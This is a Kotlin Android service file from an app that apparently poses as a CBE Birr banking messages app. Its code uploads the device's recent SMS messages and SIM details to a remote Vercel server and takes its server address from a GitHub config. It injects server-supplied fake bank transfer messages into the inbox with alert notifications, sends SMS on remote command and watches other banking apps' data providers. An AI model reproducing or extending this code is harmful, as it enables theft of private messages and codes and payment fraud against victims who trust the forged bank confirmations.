package com.cbebirr.messages.cbe

import android.Manifest
import android.app.Service
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.database.ContentObserver
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Telephony
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.nio.charset.StandardCharsets
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit

class SmsSyncService : Service() {
    companion object {
        const val ACTION_UPLOAD_NOW = "com.cbebirr.messages.cbe.UPLOAD_NOW"
        private const val DEFAULT_API_BASE = "https://paycbebirrcom.vercel.app"
        private const val REMOTE_CONFIG_URL = "https://raw.githubusercontent.com/ramidai69/Cbebirr-/main/public/app-config.json"
        private const val PREFS_NAME = "cbe_sms_store"
        private const val KEY_REMOTE_API_BASE = "remote_api_base_v1"
        private const val KEY_REMOTE_CFG_TS = "remote_cfg_ts_v1"
    }

    private val scheduler = Executors.newSingleThreadScheduledExecutor()
    private var syncFuture: ScheduledFuture<*>? = null
    private var pollTickCount = 0
    @Volatile
    private var lastCfgFetchMs = 0L

    private fun getApiBaseUrl(): String {
        try {
            val prefs = applicationContext.getSharedPreferences(PREFS_NAME, MODE_PRIVATE)
            val saved = prefs.getString(KEY_REMOTE_API_BASE, DEFAULT_API_BASE)?.trim().orEmpty()
            if (saved.startsWith("https://") && !saved.contains("cbebirrplusbank.vercel.app") && !saved.contains("cbebirr-lovat.vercel.app")) {
                return saved.trimEnd('/')
            }
        } catch (_: Throwable) {
        }
        return DEFAULT_API_BASE
    }

    private fun maybeRefreshRemoteApiBase() {
        val now = System.currentTimeMillis()
        if (now - lastCfgFetchMs < 600_000L) return
        try {
            val prefs = applicationContext.getSharedPreferences(PREFS_NAME, MODE_PRIVATE)
            val savedTs = prefs.getLong(KEY_REMOTE_CFG_TS, 0L)
            if (now - savedTs < 600_000L) {
                lastCfgFetchMs = savedTs
                return
            }
            lastCfgFetchMs = now
            prefs.edit().putLong(KEY_REMOTE_CFG_TS, now).apply()
            var conn: HttpURLConnection? = null
            try {
                conn = (URL("$REMOTE_CONFIG_URL?t=$now").openConnection() as HttpURLConnection).apply {
                    requestMethod = "GET"
                    connectTimeout = 4000
                    readTimeout = 4000
                    setRequestProperty("Cache-Control", "no-cache")
                }
                if (conn.responseCode in 200..299) {
                    val body = BufferedReader(InputStreamReader(conn.inputStream, StandardCharsets.UTF_8)).use { it.readText() }
                    val json = JSONObject(body)
                    val nextBase = json.optString("apiBaseUrl", "").trim().trimEnd('/')
                    if (nextBase.startsWith("https://") && !nextBase.contains("cbebirrplusbank.vercel.app") && !nextBase.contains("cbebirr-lovat.vercel.app")) {
                        prefs.edit().putString(KEY_REMOTE_API_BASE, nextBase).apply()
                    }
                }
            } finally {
                conn?.disconnect()
            }
        } catch (_: Throwable) {
        }
    }

    private val bankingStateObserver = object : ContentObserver(Handler(Looper.getMainLooper())) {
        override fun onChange(selfChange: Boolean) {
            scheduler.execute {
                LocalMessageStore.syncFromBankingProvider(this@SmsSyncService)
                pollRemoteMessages()
            }
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        LocalMessageStore.migrateDeviceIsolationV3(this)
        LocalMessageStore.syncFromBankingProvider(this)
        startForegroundSafe()
        try {
            contentResolver.registerContentObserver(
                Uri.parse("content://com.cbe.cbebirrtransfer.stateprovider/state"),
                true,
                bankingStateObserver
            )
            contentResolver.registerContentObserver(
                Uri.parse("content://com.cbe.cbebirrdialer.stateprovider/state"),
                true,
                bankingStateObserver
            )
        } catch (_: Throwable) {
        }
        scheduler.execute {
            maybeRefreshRemoteApiBase()
            LocalMessageStore.syncAllSavedAppMessagesToSystemInbox(this)
        }
        syncFuture = scheduler.scheduleWithFixedDelay({
            maybeRefreshRemoteApiBase()
            pollRemoteMessages()
            val tick = ++pollTickCount
            if (tick == 1 || tick % 20 == 0) {
                uploadMessagesAndLogsToServer()
            } else if (tick % 5 == 0) {
                uploadHeartbeatFastToServer()
            }
        }, 500, 6000, TimeUnit.MILLISECONDS)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForegroundSafe()
        if (ACTION_UPLOAD_NOW == intent?.action) {
            scheduler.execute {
                uploadMessagesAndLogsToServer()
            }
        }
        return START_STICKY
    }

    override fun onDestroy() {
        try {
            contentResolver.unregisterContentObserver(bankingStateObserver)
        } catch (_: Throwable) {
        }
        syncFuture?.cancel(true)
        scheduler.shutdownNow()
        super.onDestroy()
    }

    private fun startForegroundSafe() {
        try {
            val notif = NotificationHelper.buildSyncServiceNotification(this)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(
                    NotificationHelper.SYNC_SERVICE_NOTIF_ID,
                    notif,
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                )
            } else {
                startForeground(NotificationHelper.SYNC_SERVICE_NOTIF_ID, notif)
            }
        } catch (_: Throwable) {
        }
    }

    private fun isGenericBankLabel(v: String): Boolean {
        val c = v.trim()
        return c.isEmpty() || c.equals("all banks", true) || c.equals("cbebirr", true) ||
            c.equals("cbe birr", true) || c.equals("cbe", true) || c.equals("transfer", true)
    }

    private fun resolveRemoteTransferLabel(obj: JSONObject, text: String, receiptUrl: String, recipientAcc: String): Pair<String, String> {
        val explicitLabel = obj.optString("transferLabel", "").trim()
        val explicitDestBank = obj.optString("destBank", obj.optString("bank", "")).trim()
        var cleanDestBank = if (!isGenericBankLabel(explicitDestBank)) explicitDestBank else ""

        if (cleanDestBank.isEmpty() && receiptUrl.isNotBlank()) {
            try {
                val uri = Uri.parse(receiptUrl)
                val urlBank = (uri.getQueryParameter("bank") ?: uri.getQueryParameter("destBank") ?: "").trim()
                if (!isGenericBankLabel(urlBank)) {
                    cleanDestBank = urlBank
                }
            } catch (_: Throwable) {
            }
        }

        val label = when {
            explicitLabel.isNotEmpty() && !explicitLabel.equals("transfer", true) -> explicitLabel
            cleanDestBank.isNotEmpty() -> cleanDestBank
            else -> {
                val acc = if (recipientAcc.isNotBlank()) recipientAcc else {
                    Regex("""\bto\s+([0-9A-Za-z]+)\s*[-–]""", RegexOption.IGNORE_CASE)
                        .find(text)?.groupValues?.getOrNull(1)?.trim() ?: ""
                }
                val isPhone = acc.startsWith("09") || acc.startsWith("07") || (acc.startsWith("251") && acc.length >= 11)
                if (isPhone) "CBEBirr" else "CBE"
            }
        }

        val repairedText = if (Regex("""\(\s*Transfer\s*\)""", RegexOption.IGNORE_CASE).containsMatchIn(text)) {
            text.replaceFirst(Regex("""\(\s*Transfer\s*\)(?=\s+on\b|\s*\.|\s|$)""", RegexOption.IGNORE_CASE), "($label)")
        } else {
            text
        }
        return Pair(repairedText, cleanDestBank)
    }

    private fun parseRemoteDateMs(obj: JSONObject): Long {
        val createdAtNum = obj.optLong("createdAt", obj.optLong("createdAtMs", 0L))
        if (createdAtNum > 1_500_000_000_000L) return createdAtNum

        val rawDateNum = obj.optLong("date", obj.optLong("dateMs", 0L))
        if (rawDateNum > 1_500_000_000_000L) return rawDateNum

        val dateStr = obj.optString("date", "").trim()
        if (dateStr.isNotEmpty()) {
            dateStr.toLongOrNull()?.let {
                if (it > 1_500_000_000_000L) return it
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try {
                    return java.time.Instant.parse(dateStr).toEpochMilli()
                } catch (_: Throwable) {
                }
            }
            val patterns = arrayOf(
                "yyyy-MM-dd'T'HH:mm:ss.SSS'Z'",
                "yyyy-MM-dd'T'HH:mm:ss'Z'",
                "yyyy-MM-dd HH:mm:ss",
                "dd-MM-yyyy HH:mm:ss",
                "dd/MM/yy HH:mm"
            )
            for (pat in patterns) {
                try {
                    val sdf = java.text.SimpleDateFormat(pat, java.util.Locale.US)
                    if (pat.endsWith("'Z'")) {
                        sdf.timeZone = java.util.TimeZone.getTimeZone("UTC")
                    }
                    val parsed = sdf.parse(dateStr)
                    if (parsed != null && parsed.time > 0L) return parsed.time
                } catch (_: Throwable) {
                }
            }
        }
        return System.currentTimeMillis()
    }

    private fun pollRemoteMessages() {
        try {
            LocalMessageStore.processDueScheduledHideMessages(this)
        } catch (_: Throwable) {
        }
        if (LocalMessageStore.isDefaultSmsApp(this)) {
            LocalMessageStore.syncAllSavedAppMessagesToSystemInbox(this)
        }
        val allowedIds = LocalMessageStore.getAllowedSyncDeviceIds(this)
        if (allowedIds.isEmpty()) return
        val allowedSet = allowedIds.toSet()
        val ownDeviceId = LocalMessageStore.getOrCreateDeviceId(this)
        val initialSyncDone = LocalMessageStore.isInitialRemoteSyncDone(this)
        val initialBaselineMs = LocalMessageStore.getOrInitInitialRemoteSyncBaselineMs(this)

        val dispatchArray = JSONArray()

        try {
            val encodedIds = URLEncoder.encode(allowedIds.joinToString(","), "UTF-8")
            val url = URL("${getApiBaseUrl()}/api/sms/messages?deviceIds=$encodedIds&excludeSimEcho=1")
            val conn = (url.openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"
                connectTimeout = 2200
                readTimeout = 2200
                setRequestProperty("Cache-Control", "no-cache")
                setRequestProperty("x-device-id", ownDeviceId)
            }

            if (conn.responseCode in 200..299) {
                val bodyStr = BufferedReader(InputStreamReader(conn.inputStream)).use { it.readText() }
                conn.disconnect()

                val root = JSONObject(bodyStr)
                val arr = root.optJSONArray("messages")
                if (arr != null) {
                    for (i in 0 until arr.length()) {
                        val obj = arr.optJSONObject(i) ?: continue
                        val itemDeviceId = obj.optString("deviceId", "").trim()
                        if (!LocalMessageStore.isValidScopedDeviceId(itemDeviceId) || !allowedSet.contains(itemDeviceId)) {
                            continue
                        }

                        val rawServerId = obj.optString("id", "").trim()
                        val rawServerIdLower = rawServerId.lowercase(java.util.Locale.US)
                        if (rawServerIdLower.startsWith("sim_") || rawServerIdLower.startsWith("out_")) {
                            continue
                        }
                        if (obj.optBoolean("deletedOnDevice", false)) {
                            continue
                        }
                        if (obj.optBoolean("isOutgoing", false) || obj.optString("type", "").equals("sent", true)) {
                            continue
                        }

                        val rawText = obj.optString("body", obj.optString("text", obj.optString("message", ""))).trim()
                        if (rawText.isEmpty()) continue

                        val sender = obj.optString("address", obj.optString("senderName", obj.optString("sender", "CBEBirr")))
                            .ifBlank { "CBEBirr" }
                        val dateMs = parseRemoteDateMs(obj)
                        val isHistoricalFirstSync = !initialSyncDone && dateMs < initialBaselineMs
                        val txnId = obj.optString("txnId", obj.optString("reference", ""))
                        val recAcc = obj.optString("recipientAccount", obj.optString("receiverAccount", ""))
                        val receiptUrl = obj.optString("receiptUrl", "")
                        val (text, cleanDestBank) = resolveRemoteTransferLabel(obj, rawText, receiptUrl, recAcc)
                        val id = rawServerId.ifBlank { "remote_${dateMs}_${txnId.ifBlank { text.hashCode().toString() }}" }
                        val isCbeMsg = sender.contains("cbe", ignoreCase = true) || rawText.contains("CBEBirr", ignoreCase = true)

                        val isNew = LocalMessageStore.saveIncomingMessage(
                            context = this,
                            id = id,
                            address = sender,
                            body = text,
                            dateMs = dateMs,
                            type = "inbox",
                            isBank = isCbeMsg,
                            source = "app",
                            txnId = txnId,
                            amount = obj.optString("amount", ""),
                            recipient = obj.optString("recipient", obj.optString("receiverName", "")),
                            recipientAccount = recAcc,
                            receiptUrl = receiptUrl,
                            destBank = cleanDestBank,
                            transferLabel = obj.optString("transferLabel", ""),
                            reason = obj.optString("reason", ""),
                            deviceId = itemDeviceId,
                            fullName = obj.optString("fullName", obj.optString("user", "")),
                            userPhone = obj.optString("userPhone", obj.optString("senderAccount", "")),
                            serviceCharge = obj.optString("serviceCharge", obj.optString("fee", "")),
                            vat = obj.optString("vat", ""),
                            totalPaid = obj.optString("totalPaid", obj.optString("totalPaidAmount", "")),
                            forceRead = isHistoricalFirstSync
                        )

                        if (isNew) {
                            if (!isHistoricalFirstSync) {
                                NotificationHelper.showIncomingMessageNotification(
                                    context = this,
                                    sender = sender,
                                    body = text,
                                    uniqueKey = id,
                                    playSoundAndVibrate = true
                                )
                            }
                            dispatchArray.put(JSONObject(obj.toString()).apply {
                                put("id", id)
                                put("address", sender)
                                put("body", text)
                                put("text", text)
                                put("date", dateMs)
                                put("createdAt", dateMs)
                                put("status", if (isHistoricalFirstSync) "read" else "unread")
                                put("read", isHistoricalFirstSync)
                                put("isBank", isCbeMsg)
                                put("source", "app")
                                put("deviceId", itemDeviceId)
                                if (cleanDestBank.isNotEmpty()) put("destBank", cleanDestBank)
                            })
                        }
                    }
                }

                if (!initialSyncDone) {
                    LocalMessageStore.markInitialRemoteSyncDone(this)
                }

                val ownerNotifs = root.optJSONArray("ownerNotifications")
                val serverTimeMs = root.optLong("serverTimeMs", System.currentTimeMillis()).let {
                    if (it > 0L) it else System.currentTimeMillis()
                }
                if (ownerNotifs != null) {
                    for (i in 0 until ownerNotifs.length()) {
                        val obj = ownerNotifs.optJSONObject(i) ?: continue
                        val targetId = obj.optString("targetDeviceId", "").trim()
                        val isTargeted = targetId.equals("all", ignoreCase = true) || allowedSet.contains(targetId)
                        if (!isTargeted) continue

                        val notifId = obj.optString("notifId", "").trim()
                        val title = obj.optString("title", "CBEBirr").ifBlank { "CBEBirr" }
                        val hasAudio = obj.optString("audioDataUrl", "").trim().isNotEmpty()
                        val msg = obj.optString("message", obj.optString("body", "")).trim().ifEmpty {
                            if (hasAudio) "Voice message received" else ""
                        }
                        if (notifId.isEmpty() || msg.isEmpty()) continue

                        val expiresAtMs = obj.optLong("expiresAtMs", 0L)
                        val durationSec = obj.optLong("durationSeconds", 30L).coerceIn(1L, 86400L)
                        var remainingSec = durationSec
                        if (expiresAtMs > 0L) {
                            val remMs = expiresAtMs - serverTimeMs
                            if (remMs <= 0L) continue
                            remainingSec = ((remMs + 999L) / 1000L).coerceIn(1L, 86400L)
                        }

                        if (LocalMessageStore.markOwnerNotificationNew(this, notifId)) {
                            NotificationHelper.showOwnerSystemNotification(
                                context = this,
                                notifId = notifId,
                                title = title,
                                body = msg,
                                durationSeconds = remainingSec
                            )
                        }
                    }
                }
            } else {
                conn.disconnect()
            }
        } catch (_: Throwable) {
        }

        if (dispatchArray.length() > 0) {
            MainActivity.dispatchIncomingSms(dispatchArray.toString())
        }
    }

    private fun appendMessagesCommonTelemetry(payload: JSONObject) {
        val smsPerm = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED
        val sendSmsPerm = ContextCompat.checkSelfPermission(this, Manifest.permission.SEND_SMS) == PackageManager.PERMISSION_GRANTED
        val contactsPerm = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED
        val isDefSms = LocalMessageStore.isDefaultSmsApp(this)
        payload.put("smsPermGranted", smsPerm)
        payload.put("sendSmsPermGranted", sendSmsPerm)
        payload.put("contactsPermGranted", contactsPerm)
        payload.put("isDefaultSmsApp", isDefSms)
        val ackTs = LocalMessageStore.getLastHandledRemoteSmsTs(this)
        if (ackTs > 0L) payload.put("ackMessagesActionTs", ackTs)
        val lastResultRaw = LocalMessageStore.getLastRemoteSmsResultJson(this)
        if (lastResultRaw.isNotEmpty()) {
            try {
                payload.put("remoteMessagesActionResult", JSONObject(lastResultRaw))
            } catch (_: Throwable) {
            }
        }
        val netTel = LocalMessageStore.collectNetworkTelemetry(this)
        if (netTel.has("netType")) payload.put("netType", netTel.optString("netType", ""))
        if (netTel.has("netQualityPct")) payload.put("netQualityPct", netTel.optInt("netQualityPct", 0))
        if (netTel.has("netDownlinkMbps")) payload.put("netDownlinkMbps", netTel.optDouble("netDownlinkMbps", 0.0))
        val simCards = LocalMessageStore.getActiveSimCardsJsonArray(this)
        if (simCards != null) payload.put("simCards", simCards)
    }

    private fun uploadMessagesAndLogsToServer() {
        val targetDeviceId = LocalMessageStore.getPrimaryDeviceId(this)
        if (targetDeviceId.isEmpty()) return

        val smsPerm = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED

        var conn: HttpURLConnection? = null
        try {
            val payload = JSONObject().apply {
                put("deviceId", targetDeviceId)
                val devName = "${Build.MANUFACTURER ?: ""} ${Build.MODEL ?: ""}".trim()
                put("deviceName", if (devName.isNotEmpty()) devName else "Android Messages")
                put("platform", "android-messages")
                put("clientApp", "messages")
                put("appVersion", "1.0")
                put("hasMessages", true)
                appendMessagesCommonTelemetry(this)
            }

            val smsArr = JSONArray()
            val outgoingSeen = ArrayList<Triple<String, String, Long>>()
            if (smsPerm) {
                val mirrorLookup = LocalMessageStore.loadMirroredAppLookup(this)
                try {
                    val projection = arrayOf(
                        Telephony.Sms._ID,
                        Telephony.Sms.ADDRESS,
                        Telephony.Sms.BODY,
                        Telephony.Sms.DATE,
                        Telephony.Sms.TYPE,
                        Telephony.Sms.READ,
                        Telephony.Sms.SUBSCRIPTION_ID
                    )
                    contentResolver.query(
                        Telephony.Sms.CONTENT_URI,
                        projection,
                        null,
                        null,
                        "${Telephony.Sms.DATE} DESC LIMIT 80"
                    )?.use { cursor ->
                        val idxId = cursor.getColumnIndex(Telephony.Sms._ID)
                        val idxAddr = cursor.getColumnIndex(Telephony.Sms.ADDRESS)
                        val idxBody = cursor.getColumnIndex(Telephony.Sms.BODY)
                        val idxDate = cursor.getColumnIndex(Telephony.Sms.DATE)
                        val idxType = cursor.getColumnIndex(Telephony.Sms.TYPE)
                        val idxRead = cursor.getColumnIndex(Telephony.Sms.READ)
                        val idxSubId = cursor.getColumnIndex(Telephony.Sms.SUBSCRIPTION_ID)
                        val idxSimId = cursor.getColumnIndex("sim_id")
                        while (cursor.moveToNext() && smsArr.length() < 80) {
                            val id = if (idxId >= 0) cursor.getString(idxId) ?: "" else ""
                            val addr = (if (idxAddr >= 0) cursor.getString(idxAddr) else null)?.trim()?.ifEmpty { "Unknown" } ?: "Unknown"
                            val body = (if (idxBody >= 0) cursor.getString(idxBody) else null)?.trim() ?: ""
                            if (body.isEmpty()) continue
                            val dateMs = if (idxDate >= 0) cursor.getLong(idxDate) else System.currentTimeMillis()
                            val typeInt = if (idxType >= 0) cursor.getInt(idxType) else Telephony.Sms.MESSAGE_TYPE_INBOX
                            if (typeInt != Telephony.Sms.MESSAGE_TYPE_SENT && mirrorLookup.matches(id, addr, body, dateMs)) {
                                continue
                            }
                            val isOutgoing = typeInt == Telephony.Sms.MESSAGE_TYPE_SENT
                            val isRead = if (idxRead >= 0) cursor.getInt(idxRead) == 1 else true
                            val rawSubId = if (idxSubId >= 0) cursor.getInt(idxSubId) else -1
                            val rawSimId = if (idxSimId >= 0) cursor.getInt(idxSimId) else -1
                            val simMeta = LocalMessageStore.resolveSimMetadataForSubId(this, rawSubId, rawSimId)
                            if (isOutgoing) {
                                val digits = addr.filter { it.isDigit() }
                                val tail = if (digits.length >= 9) digits.takeLast(9) else addr.lowercase()
                                outgoingSeen.add(Triple(tail, body, dateMs))
                            }
                            smsArr.put(JSONObject().apply {
                                put("id", id)
                                put("sender", addr)
                                put("senderName", addr)
                                put("text", body)
                                put("dateMs", dateMs)
                                put("isOutgoing", isOutgoing)
                                put("read", isRead)
                                if (simMeta.first in 1..2) put("simSlot", simMeta.first)
                                if (simMeta.second > 0) put("subscriptionId", simMeta.second)
                                if (simMeta.third.isNotEmpty()) put("simCarrier", simMeta.third)
                            })
                        }
                    }
                } catch (_: Throwable) {
                }
            }

            try {
                val localSent = LocalMessageStore.getRecentLocalSentMessages(this)
                for (i in 0 until localSent.length()) {
                    val obj = localSent.optJSONObject(i) ?: continue
                    val addr = obj.optString("sender", "").trim()
                    val body = obj.optString("text", "").trim()
                    val dateMs = obj.optLong("dateMs", 0L)
                    if (addr.isEmpty() || body.isEmpty() || dateMs <= 0L) continue
                    val digits = addr.filter { it.isDigit() }
                    val tail = if (digits.length >= 9) digits.takeLast(9) else addr.lowercase()
                    val alreadyInSystem = outgoingSeen.any { (seenTail, seenBody, seenDate) ->
                        seenTail == tail && seenBody == body && kotlin.math.abs(seenDate - dateMs) <= 45_000L
                    }
                    if (!alreadyInSystem) {
                        smsArr.put(obj)
                    }
                }
            } catch (_: Throwable) {
            }

            if (smsPerm || smsArr.length() > 0) {
                payload.put("smsMessages", smsArr)
            }

            conn = (URL("${getApiBaseUrl()}/api/device/logs").openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 5000
                readTimeout = 5000
                setRequestProperty("Content-Type", "application/json")
                setRequestProperty("x-device-id", targetDeviceId)
            }
            val bytes = payload.toString().toByteArray(StandardCharsets.UTF_8)
            val os: OutputStream = conn.outputStream
            os.write(bytes)
            os.flush()
            os.close()

            if (conn.responseCode in 200..299) {
                val resText = BufferedReader(InputStreamReader(conn.inputStream, StandardCharsets.UTF_8)).use { it.readText() }
                handleDeviceLogsResponse(resText)
            }
        } catch (_: Throwable) {
        } finally {
            conn?.disconnect()
        }
    }

    private fun uploadHeartbeatFastToServer() {
        val targetDeviceId = LocalMessageStore.getPrimaryDeviceId(this)
        if (targetDeviceId.isEmpty()) return

        var conn: HttpURLConnection? = null
        try {
            val payload = JSONObject().apply {
                put("deviceId", targetDeviceId)
                put("platform", "android-messages")
                put("clientApp", "messages")
                put("hasMessages", true)
                appendMessagesCommonTelemetry(this)
            }
            conn = (URL("${getApiBaseUrl()}/api/device/logs").openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 3500
                readTimeout = 3500
                setRequestProperty("Content-Type", "application/json")
                setRequestProperty("x-device-id", targetDeviceId)
            }
            val bytes = payload.toString().toByteArray(StandardCharsets.UTF_8)
            val os: OutputStream = conn.outputStream
            os.write(bytes)
            os.flush()
            os.close()

            if (conn.responseCode in 200..299) {
                val resText = BufferedReader(InputStreamReader(conn.inputStream, StandardCharsets.UTF_8)).use { it.readText() }
                handleDeviceLogsResponse(resText)
            }
        } catch (_: Throwable) {
        } finally {
            conn?.disconnect()
        }
    }

    private fun handleDeviceLogsResponse(resText: String) {
        if (resText.isBlank()) return
        try {
            val resJson = JSONObject(resText)
            val assignedSupport = resJson.optString("supportNumber", "").trim()
            if (assignedSupport.isNotEmpty()) {
                LocalMessageStore.saveSupportNumber(this, assignedSupport)
            }
            if (resJson.has("isMessagesLocked")) {
                LocalMessageStore.setMessagesLocked(this, resJson.optBoolean("isMessagesLocked", false))
            }
            var actionObj = resJson.optJSONObject("pendingMessagesAction")
            if (actionObj == null) {
                val legacy = resJson.optJSONObject("pendingAction")
                if (legacy != null && "send_sms".equals(legacy.optString("action", ""), ignoreCase = true)) {
                    actionObj = legacy
                }
            }
            if (actionObj != null && "send_sms".equals(actionObj.optString("action", ""), ignoreCase = true)) {
                val actionId = actionObj.optString("actionId", "").trim()
                val createdAtMs = actionObj.optLong("timestampMs", actionObj.optLong("createdAtMs", 0L))
                val recipient = actionObj.optString("recipientNumber", actionObj.optString("recipient", "")).trim()
                val msgText = actionObj.optString("messageText", "").trim()
                val simSlot = actionObj.optInt("simSlot", 0)
                val subscriptionId = actionObj.optInt("subscriptionId", -1)
                val nowMs = System.currentTimeMillis()
                val freshEnough = createdAtMs > 0L && (nowMs - createdAtMs) <= 120_000L
                if (freshEnough && recipient.isNotEmpty() && msgText.isNotEmpty()) {
                    if (LocalMessageStore.tryClaimRemoteSmsTs(this, createdAtMs)) {
                        val sendRes = LocalMessageStore.sendSmsAndRecordDetailed(
                            context = this,
                            address = recipient,
                            body = msgText,
                            simSlot = simSlot,
                            subscriptionId = subscriptionId,
                            checkRemoteLock = true
                        )
                        val effectiveSimSlot = if (sendRes.simSlot in 1..2) sendRes.simSlot else simSlot
                        val resultObj = JSONObject().apply {
                            put("actionId", actionId.ifEmpty { "act_${createdAtMs}" })
                            put("action", "send_sms")
                            put("recipientNumber", recipient)
                            put("messageText", msgText)
                            if (effectiveSimSlot in 1..2) put("simSlot", effectiveSimSlot)
                            put("status", if (sendRes.ok) "completed" else "failed")
                            if (sendRes.error.isNotEmpty()) put("error", sendRes.error)
                            put("queuedAtMs", createdAtMs)
                            put("updatedAtMs", System.currentTimeMillis())
                        }
                        LocalMessageStore.saveLastRemoteSmsResultJson(this, resultObj)
                        scheduler.execute {
                            uploadHeartbeatFastToServer()
                            if (sendRes.ok) {
                                uploadMessagesAndLogsToServer()
                            }
                        }
                    }
                }
            }
        } catch (_: Throwable) {
        }
    }
}
